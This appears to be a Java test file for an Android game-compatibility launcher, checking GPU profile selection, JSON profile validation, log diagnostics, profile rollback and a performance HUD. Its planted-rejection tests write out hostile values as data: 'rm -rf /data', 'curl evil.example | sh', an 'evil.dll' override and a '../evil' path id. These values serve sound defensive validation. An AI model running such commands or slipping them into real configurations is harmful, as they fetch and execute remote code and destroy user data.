package com.dreamscape.dreamplay.core;

import java.nio.charset.StandardCharsets;

import java.nio.file.Files;
import java.nio.file.Path;
import java.util.List;

/**
 * Plain-main unit tests (no JUnit). Prints PASS/FAIL per check and exits
 * non-zero on any failure. Includes planted cases that MUST be rejected:
 * a compat profile carrying an executable command, and DX12 / modern DXVK
 * on the Adreno 610 reference device.
 */
public final class CoreTests {
    private static int passed = 0;
    private static int failed = 0;

    @FunctionalInterface
    private interface ThrowingRunnable { void run() throws Exception; }

    private static void check(String name, boolean condition) {
        if (condition) { passed++; System.out.println("PASS " + name); }
        else { failed++; System.out.println("FAIL " + name); }
    }

    private static void checkEquals(String name, Object expected, Object actual) {
        boolean ok = expected == null ? actual == null : expected.equals(actual);
        if (!ok) System.out.println("     expected=" + expected + " actual=" + actual);
        check(name, ok);
    }

    private static void checkThrows(String name, Class<? extends Throwable> type, ThrowingRunnable body) {
        try {
            body.run();
            System.out.println("     expected " + type.getSimpleName() + " but nothing was thrown");
            check(name, false);
        } catch (Throwable t) {
            if (!type.isInstance(t)) System.out.println("     wrong exception: " + t);
            check(name, type.isInstance(t));
        }
    }

    public static void main(String[] args) throws Exception {
        deviceProfileTests();
        compatProfileTests();
        plantedRejectionTests();
        diagnosticsTests();
        lastGoodStoreTests();
        perfHudTests();
        int[] gaps = GapTests.run();
        passed += gaps[0];
        failed += gaps[1];
        int[] expansion = ExpansionTests.run();
        passed += expansion[0];
        failed += expansion[1];
        int[] techniques = TechniqueTests.run();
        passed += techniques[0];
        failed += techniques[1];
        int[] competitors = CompetitorTests.run();
        passed += competitors[0];
        failed += competitors[1];
        int[] storeAuth = StoreAuthTests.run();
        passed += storeAuth[0];
        failed += storeAuth[1];
        int[] gameNative = GameNativeTests.run();
        passed += gameNative[0];
        failed += gameNative[1];
        int[] manifestKeystore = ManifestKeystoreTests.run();
        passed += manifestKeystore[0];
        failed += manifestKeystore[1];
        int[] linux = LinuxSurfaceTests.run();
        passed += linux[0];
        failed += linux[1];
        System.out.println("----");
        System.out.println("RESULT: " + passed + " passed, " + failed + " failed");
        if (failed > 0) System.exit(1);
    }

    private static void deviceProfileTests() {
        DeviceProfile a74 = DeviceProfile.oppoA74Reference();
        checkEquals("A74 vendor is Adreno", GpuVendor.ADRENO, a74.vendor());
        checkEquals("A74 model parsed", "Adreno 610", a74.gpuModel());
        checkEquals("A74 series parsed", 610, a74.gpuSeries());
        checkEquals("A74 tier WEAK", DeviceTier.WEAK, a74.tier());
        check("A74 no DX12", !a74.supportsDx12());
        check("A74 no modern DXVK", !a74.supportsModernDxvk());
        checkEquals("A74 DX11 -> DXVK-Sarek", GraphicsPath.DXVK_SAREK, a74.chooseGraphicsPath(11));
        checkEquals("A74 DX9 -> DXVK-Sarek", GraphicsPath.DXVK_SAREK, a74.chooseGraphicsPath(9));
        checkEquals("A74 DirectDraw -> WineD3D", GraphicsPath.WINE_D3D, a74.chooseGraphicsPath(7));
        checkEquals("A74 no-D3D -> WineD3D", GraphicsPath.WINE_D3D, a74.chooseGraphicsPath(0));
        checkThrows("A74 DX12 choice throws", UnsupportedGraphicsException.class,
                () -> a74.chooseGraphicsPath(12));
        check("A74 rejects DXVK_MODERN", !a74.allowsGraphicsPath(GraphicsPath.DXVK_MODERN, 11));
        check("A74 rejects VKD3D", !a74.allowsGraphicsPath(GraphicsPath.VKD3D, 12));
        check("A74 allows DXVK_SAREK DX11", a74.allowsGraphicsPath(GraphicsPath.DXVK_SAREK, 11));

        // Even a lying probe (Vulkan 1.3 on a 610) must not unlock modern DXVK.
        DeviceProfile lying610 = DeviceProfile.fromProbes("Adreno 610", "1.3", 12288, 36, 90, false);
        check("Adreno 610 + claimed Vulkan 1.3 still no modern DXVK", !lying610.supportsModernDxvk());
        check("Adreno 610 + claimed Vulkan 1.3 still no DX12", !lying610.supportsDx12());

        DeviceProfile strong = DeviceProfile.fromProbes("Adreno (TM) 730", "1.3.284", 12288, 36, 90, false);
        checkEquals("Adreno 730 tier STRONG", DeviceTier.STRONG, strong.tier());
        checkEquals("Strong DX11 -> modern DXVK", GraphicsPath.DXVK_MODERN, strong.chooseGraphicsPath(11));
        checkEquals("Strong DX12 -> VKD3D", GraphicsPath.VKD3D, strong.chooseGraphicsPath(12));
        check("Strong supports DX12", strong.supportsDx12());

        DeviceProfile hotStrong = DeviceProfile.fromProbes("Adreno 730", "1.3", 12288, 48, 90, false);
        check("Hot device throttled", hotStrong.isThermallyThrottled());
        checkEquals("Hot strong demoted to WEAK effective", DeviceTier.WEAK, hotStrong.effectiveTier());
        checkEquals("Hot strong DX11 falls back to Sarek", GraphicsPath.DXVK_SAREK, hotStrong.chooseGraphicsPath(11));

        DeviceProfile lowBattery = DeviceProfile.fromProbes("Adreno 730", "1.3", 12288, 36, 10, false);
        check("Low battery critical", lowBattery.isBatteryCritical());
        DeviceProfile charging = DeviceProfile.fromProbes("Adreno 730", "1.3", 12288, 36, 10, true);
        check("Charging low battery not critical", !charging.isBatteryCritical());

        DeviceProfile maliOld = DeviceProfile.fromProbes("Mali-G52", "1.1", 4096, 36, 80, false);
        checkEquals("Mali vendor parsed", GpuVendor.MALI, maliOld.vendor());
        checkEquals("Old Mali DX9 -> DXVK-legacy", GraphicsPath.DXVK_LEGACY, maliOld.chooseGraphicsPath(9));

        DeviceProfile xclipse = DeviceProfile.fromProbes("Xclipse 920", "1.3", 8192, 36, 80, false);
        checkEquals("Xclipse vendor parsed", GpuVendor.XCLIPSE, xclipse.vendor());

        DeviceProfile noVulkan = DeviceProfile.fromProbes("Mali-G31", null, 3072, 36, 80, false);
        check("No Vulkan detected", !noVulkan.hasVulkan());
        checkEquals("No Vulkan DX9 -> WineD3D", GraphicsPath.WINE_D3D, noVulkan.chooseGraphicsPath(9));
        check("No Vulkan rejects DXVK", !noVulkan.allowsGraphicsPath(GraphicsPath.DXVK_LEGACY, 9));

        DeviceProfile unknown = DeviceProfile.fromProbes("SomeGPU X1", "1.3", 16384, 36, 80, false);
        checkEquals("Unknown GPU vendor OTHER", GpuVendor.OTHER, unknown.vendor());
        check("Unknown GPU never assumed modern", !unknown.supportsModernDxvk());
    }

    private static void compatProfileTests() {
        DeviceProfile a74 = DeviceProfile.oppoA74Reference();
        for (Preset preset : Preset.values()) {
            CompatProfile p = CompatProfile.fromPreset("test-" + preset.name().toLowerCase(), "Test Game", preset);
            boolean ok = true;
            try { p.validateForDevice(a74); } catch (RuntimeException e) { ok = false; }
            check("Preset " + preset + " valid on Adreno 610", ok);
            checkEquals("Preset " + preset + " JSON roundtrip", p, CompatProfile.fromJson(p.toJson()));
        }

        CompatProfile dino = CompatProfile.fromPreset("dino-storm", "Dino Storm", Preset.DINO_STORM);
        checkEquals("DinoStorm engine Box64", Engine.BOX64, dino.engine());
        checkEquals("DinoStorm path Sarek", GraphicsPath.DXVK_SAREK, dino.graphicsPath());
        checkEquals("LinuxLight engine FEX", Engine.FEX,
                CompatProfile.fromPreset("linux-light", "Linux Game", Preset.LINUX_LIGHT).engine());

        // Escaping roundtrip: quotes, backslash, newline, Arabic text.
        CompatProfile tricky = new CompatProfile("tricky", "Game \"X\" \\ test", null,
                Engine.BOX64, GraphicsPath.WINE_D3D, 9, 1024, 768, 30, 0, "line1\nline2 مجلس");
        checkEquals("JSON escaping roundtrip", tricky, CompatProfile.fromJson(tricky.toJson()));

        // Strong device upgrades Sarek -> modern; weak device keeps Sarek.
        DeviceProfile strong = DeviceProfile.fromProbes("Adreno 730", "1.3", 12288, 36, 90, false);
        CompatProfile dx11 = CompatProfile.fromPreset("dx11-game", "DX11 Game", Preset.DX11_LIGHT);
        checkEquals("DX11Light on strong -> modern DXVK", GraphicsPath.DXVK_MODERN,
                dx11.resolvedFor(strong).graphicsPath());
        checkEquals("DX11Light on A74 stays Sarek", GraphicsPath.DXVK_SAREK,
                dx11.resolvedFor(a74).graphicsPath());

        checkThrows("Bad id rejected", IllegalArgumentException.class,
                () -> new CompatProfile("../evil", "G", null, Engine.BOX64, GraphicsPath.WINE_D3D, 9, 800, 600, 30, 0, ""));
        checkThrows("Absurd resolution rejected", IllegalArgumentException.class,
                () -> new CompatProfile("ok-id", "G", null, Engine.BOX64, GraphicsPath.WINE_D3D, 9, 99999, 600, 30, 0, ""));
        checkThrows("VKD3D with DX11 rejected", IllegalArgumentException.class,
                () -> new CompatProfile("ok-id", "G", null, Engine.BOX64, GraphicsPath.VKD3D, 11, 800, 600, 30, 0, ""));
        checkThrows("Unknown JSON field rejected", IllegalArgumentException.class,
                () -> CompatProfile.fromJson("{\"schemaVersion\":1,\"id\":\"x\",\"gameName\":\"G\","
                        + "\"engine\":\"BOX64\",\"graphicsPath\":\"WINE_D3D\",\"directX\":9,"
                        + "\"width\":800,\"height\":600,\"surprise\":true}"));
        checkThrows("Duplicate JSON key rejected", IllegalArgumentException.class,
                () -> CompatProfile.fromJson("{\"schemaVersion\":1,\"schemaVersion\":1}"));
        checkThrows("Trailing JSON content rejected", IllegalArgumentException.class,
                () -> CompatProfile.fromJson("{\"schemaVersion\":1} garbage"));
        checkThrows("Wrong schemaVersion rejected", IllegalArgumentException.class,
                () -> CompatProfile.fromJson("{\"schemaVersion\":99,\"id\":\"x\",\"gameName\":\"G\","
                        + "\"engine\":\"BOX64\",\"graphicsPath\":\"WINE_D3D\",\"directX\":9,"
                        + "\"width\":800,\"height\":600}"));
        checkThrows("String where integer expected rejected", IllegalArgumentException.class,
                () -> CompatProfile.fromJson("{\"schemaVersion\":1,\"id\":\"x\",\"gameName\":\"G\","
                        + "\"engine\":\"BOX64\",\"graphicsPath\":\"WINE_D3D\",\"directX\":\"9\","
                        + "\"width\":800,\"height\":600}"));
    }

    /** Planted malicious / impossible cases: every one MUST be refused. */
    private static void plantedRejectionTests() {
        DeviceProfile a74 = DeviceProfile.oppoA74Reference();

        checkThrows("PLANTED: profile with executable command rejected", IllegalArgumentException.class,
                () -> CompatProfile.fromJson("{\"schemaVersion\":1,\"id\":\"evil\",\"gameName\":\"Evil\","
                        + "\"engine\":\"BOX64\",\"graphicsPath\":\"WINE_D3D\",\"directX\":9,"
                        + "\"width\":800,\"height\":600,\"command\":\"rm -rf /data\"}"));
        checkThrows("PLANTED: profile with script field rejected", IllegalArgumentException.class,
                () -> CompatProfile.fromJson("{\"schemaVersion\":1,\"id\":\"evil\",\"gameName\":\"Evil\","
                        + "\"engine\":\"BOX64\",\"graphicsPath\":\"WINE_D3D\",\"directX\":9,"
                        + "\"width\":800,\"height\":600,\"script\":\"curl evil.example | sh\"}"));
        checkThrows("PLANTED: nested dll override rejected", IllegalArgumentException.class,
                () -> CompatProfile.fromJson("{\"schemaVersion\":1,\"id\":\"evil\",\"gameName\":\"Evil\","
                        + "\"engine\":\"BOX64\",\"graphicsPath\":\"WINE_D3D\",\"directX\":9,"
                        + "\"width\":800,\"height\":600,\"notes\":{\"dll\":\"evil.dll\"}}"));
        checkThrows("PLANTED: case-variant Command rejected", IllegalArgumentException.class,
                () -> CompatProfile.fromJson("{\"schemaVersion\":1,\"id\":\"evil\",\"gameName\":\"Evil\","
                        + "\"engine\":\"BOX64\",\"graphicsPath\":\"WINE_D3D\",\"directX\":9,"
                        + "\"width\":800,\"height\":600,\"Command\":\"calc.exe\"}"));

        CompatProfile dx12 = new CompatProfile("dx12-game", "DX12 Game", null,
                Engine.BOX64, GraphicsPath.VKD3D, 12, 1280, 720, 30, 0, "");
        checkThrows("PLANTED: DX12 profile on Adreno 610 rejected", UnsupportedGraphicsException.class,
                () -> dx12.validateForDevice(a74));
        checkThrows("PLANTED: DX12 resolve on Adreno 610 rejected (no silent downgrade)",
                UnsupportedGraphicsException.class, () -> dx12.resolvedFor(a74));

        CompatProfile modern = new CompatProfile("modern-game", "Modern Game", null,
                Engine.BOX64, GraphicsPath.DXVK_MODERN, 11, 1280, 720, 30, 0, "");
        checkThrows("PLANTED: modern DXVK profile on Adreno 610 rejected", UnsupportedGraphicsException.class,
                () -> modern.validateForDevice(a74));
        // ...but resolving it for the 610 safely downgrades to Sarek.
        checkEquals("Modern DXVK resolved for 610 -> Sarek", GraphicsPath.DXVK_SAREK,
                modern.resolvedFor(a74).graphicsPath());
    }

    private static void diagnosticsTests() {
        checkEquals("JNI log classified", Diagnostics.Category.JNI_JAVA,
                Diagnostics.diagnosePrimary("java.lang.UnsatisfiedLinkError: no game in java.library.path").category());
        Diagnostics.Diagnosis dll = Diagnostics.diagnosePrimary(
                "err:module:import_dll Library d3dx9_43.dll (which is needed by L\"game.exe\") not found");
        checkEquals("Missing DLL classified", Diagnostics.Category.MISSING_DLL, dll.category());
        checkEquals("Missing DLL named", "d3dx9_43.dll", dll.detail());
        checkEquals("Vulkan log classified", Diagnostics.Category.VULKAN,
                Diagnostics.diagnosePrimary("DXVK: Failed to create Vulkan instance: VK_ERROR_INCOMPATIBLE_DRIVER").category());
        checkEquals("OOM Vulkan error is MEMORY not VULKAN", Diagnostics.Category.MEMORY,
                Diagnostics.diagnosePrimary("vkAllocateMemory failed: VK_ERROR_OUT_OF_DEVICE_MEMORY").category());
        checkEquals("Bad alloc classified MEMORY", Diagnostics.Category.MEMORY,
                Diagnostics.diagnosePrimary("terminate called after throwing std::bad_alloc").category());
        checkEquals("Login failure classified", Diagnostics.Category.NETWORK_LOGIN,
                Diagnostics.diagnosePrimary("Login failed: connection timed out").category());
        checkEquals("Thermal classified", Diagnostics.Category.THERMAL,
                Diagnostics.diagnosePrimary("thermal throttling active, battery temperature high").category());
        checkEquals("Empty log -> UNKNOWN", Diagnostics.Category.UNKNOWN,
                Diagnostics.diagnosePrimary("").category());
        checkEquals("Unrecognized log -> UNKNOWN", Diagnostics.Category.UNKNOWN,
                Diagnostics.diagnosePrimary("everything is fine, game started").category());

        List<Diagnostics.Diagnosis> multi = Diagnostics.analyze(
                "VK_ERROR_DEVICE_LOST\nLogin failed: invalid credentials\n");
        check("Multi-error log yields 2 diagnoses", multi.size() == 2);
        for (Diagnostics.Diagnosis d : multi) {
            check("Diagnosis " + d.category() + " has one fix + ordered fallback",
                    d.suggestedFix() != null && !d.suggestedFix().isBlank()
                            && d.fallbackSteps().size() >= 2);
        }
    }

    private static void lastGoodStoreTests() throws Exception {
        Path dir = Files.createTempDirectory("dreamplay-core-test");
        try {
            LastGoodStore store = new LastGoodStore(dir);
            CompatProfile good = CompatProfile.fromPreset("dino-storm", "Dino Storm", Preset.DINO_STORM);
            CompatProfile experimental = good.withResolution(1920, 1080);

            check("Empty store: no current", store.loadCurrent().isEmpty());
            checkThrows("Rollback with no last-good throws", java.io.IOException.class,
                    () -> store.rollbackToLastGood(0));

            LastGoodStore.Stored s1 = store.saveCurrent(good, 0);
            checkEquals("First save revision 1", 1L, s1.revision());
            store.markCurrentAsGood(0);
            checkEquals("Last-good is the good profile", good,
                    store.loadLastGood().orElseThrow().profile());

            LastGoodStore.Stored s2 = store.saveCurrent(experimental, s1.revision());
            checkEquals("Experimental becomes current", experimental,
                    store.loadCurrent().orElseThrow().profile());

            // Conflict: a stale writer must be refused, file untouched.
            checkThrows("Stale-revision save conflicts (not silent overwrite)",
                    LastGoodStore.ConflictException.class, () -> store.saveCurrent(good, s1.revision()));
            checkEquals("Current unchanged after conflict", experimental,
                    store.loadCurrent().orElseThrow().profile());
            checkThrows("Stale-revision rollback conflicts",
                    LastGoodStore.ConflictException.class, () -> store.rollbackToLastGood(s1.revision()));

            LastGoodStore.Stored rolled = store.rollbackToLastGood(s2.revision());
            checkEquals("Rollback restores last-good instantly", good, rolled.profile());
            checkEquals("Current is last-good after rollback", good,
                    store.loadCurrent().orElseThrow().profile());

            // Corrupted slot is reported, never silently overwritten.
            Files.write(dir.resolve("current.json"), ("{not json").getBytes(StandardCharsets.UTF_8));
            checkThrows("Corrupted current reported", java.io.IOException.class, store::loadCurrent);
            checkThrows("Save over corrupted current refused", java.io.IOException.class,
                    () -> store.saveCurrent(good, 99));
        } finally {
            try (var stream = Files.list(dir)) {
                for (Path p : stream.toList()) Files.deleteIfExists(p);
            }
            Files.deleteIfExists(dir);
        }
    }

    private static void perfHudTests() {
        var hud = new PerfHud(60);
        for (int i = 0; i <= 60; i++) hud.onFrame(i * 17L); // ~58.8 fps
        var st = hud.stats();
        check("measured fps from intervals", st.frames() == 60 && st.fps() > 58 && st.fps() < 60);
        check("p95/p99 present", st.p95FrameMs() == 17 && st.p99FrameMs() == 17);
        check("no jank at steady 17ms", st.jankFrames() == 0);

        var stutter = new PerfHud(60);
        long t = 0;
        for (int i = 0; i < 100; i++) { stutter.onFrame(t); t += (i == 99 ? 200 : 16); }
        stutter.onFrame(t);
        var ss = stutter.stats();
        check("jank counted", ss.jankFrames() == 1);
        check("1%-low = worst-mean (HudModel def) exposes stutter",
                ss.onePercentLowFps() < 10 && ss.fps() > 50);

        check("thermal thresholds 40/45/48 + NaN unknown",
                PerfHud.thermalState(Double.NaN) == PerfHud.ThermalState.UNKNOWN
                        && PerfHud.thermalState(39) == PerfHud.ThermalState.NORMAL
                        && PerfHud.thermalState(40) == PerfHud.ThermalState.WARM
                        && PerfHud.thermalState(45) == PerfHud.ThermalState.HOT
                        && PerfHud.thermalState(48) == PerfHud.ThermalState.CRITICAL);

        var drain = new PerfHud(60);
        drain.onSensors(new PerfHud.Sensors(0, 40, 100, false, 1000, -1, -1, -1));
        drain.onSensors(new PerfHud.Sensors(3_600_000, 46, 80, false, 1000, -1, -1, -1));
        check("battery drain 20%/h, 240 min left (PerfMetrics kept)",
                Math.abs(drain.stats().batteryDrainPercentPerHour() - 20) < 0.01
                        && Math.abs(drain.stats().estimatedMinutesRemaining() - 240) < 0.01
                        && drain.stats().maxTemperatureCelsius() == 46);

        var linesHud = new PerfHud(60);
        for (int i = 0; i <= 30; i++) linesHud.onFrame(i * 17L);
        var ar = linesHud.lines(PerfHud.Settings.full(PerfHud.Language.AR),
                new PerfHud.Sensors(0, 44, 55, true, 2048, 12, -1, -1), 10_000);
        check("AR lines with digits + input latency (HudModel kept)",
                ar.stream().anyMatch(l -> l.contains("الإطارات"))
                        && ar.stream().anyMatch(l -> l.contains("زمن الاستجابة 12 ms")));
        var cached = linesHud.lines(PerfHud.Settings.minimal(),
                PerfHud.Sensors.unknown(0), 10_100);
        check("refresh throttle returns cached lines", cached == ar);
        var unknown = linesHud.lines(PerfHud.Settings.full(PerfHud.Language.EN),
                PerfHud.Sensors.unknown(0), 20_000);
        check("unknown sensors produce no line",
                unknown.stream().noneMatch(l -> l.startsWith("Temp")
                        || l.startsWith("Battery") || l.startsWith("RAM")));

        check("critical heat -> pause", hud.suggestDegrade(
                new PerfHud.Sensors(0, 49, 80, false, -1, -1, -1, -1), 1920, 1080, 60)
                .action() == PerfHud.DegradeAction.PAUSE_AND_COOL);
        check("hot -> lower res + cap", hud.suggestDegrade(
                new PerfHud.Sensors(0, 46, 80, false, -1, -1, -1, -1), 1920, 1080, 60)
                .action() == PerfHud.DegradeAction.LOWER_RESOLUTION_AND_CAP_FPS);
        check("warm -> cap fps", hud.suggestDegrade(
                new PerfHud.Sensors(0, 42, 80, false, -1, -1, -1, -1), 1280, 720, 60)
                .action() == PerfHud.DegradeAction.CAP_FPS_30);
        check("fine -> none", hud.suggestDegrade(
                new PerfHud.Sensors(0, 36, 80, false, -1, -1, -1, -1), 1280, 720, 30)
                .action() == PerfHud.DegradeAction.NONE);
    }
}
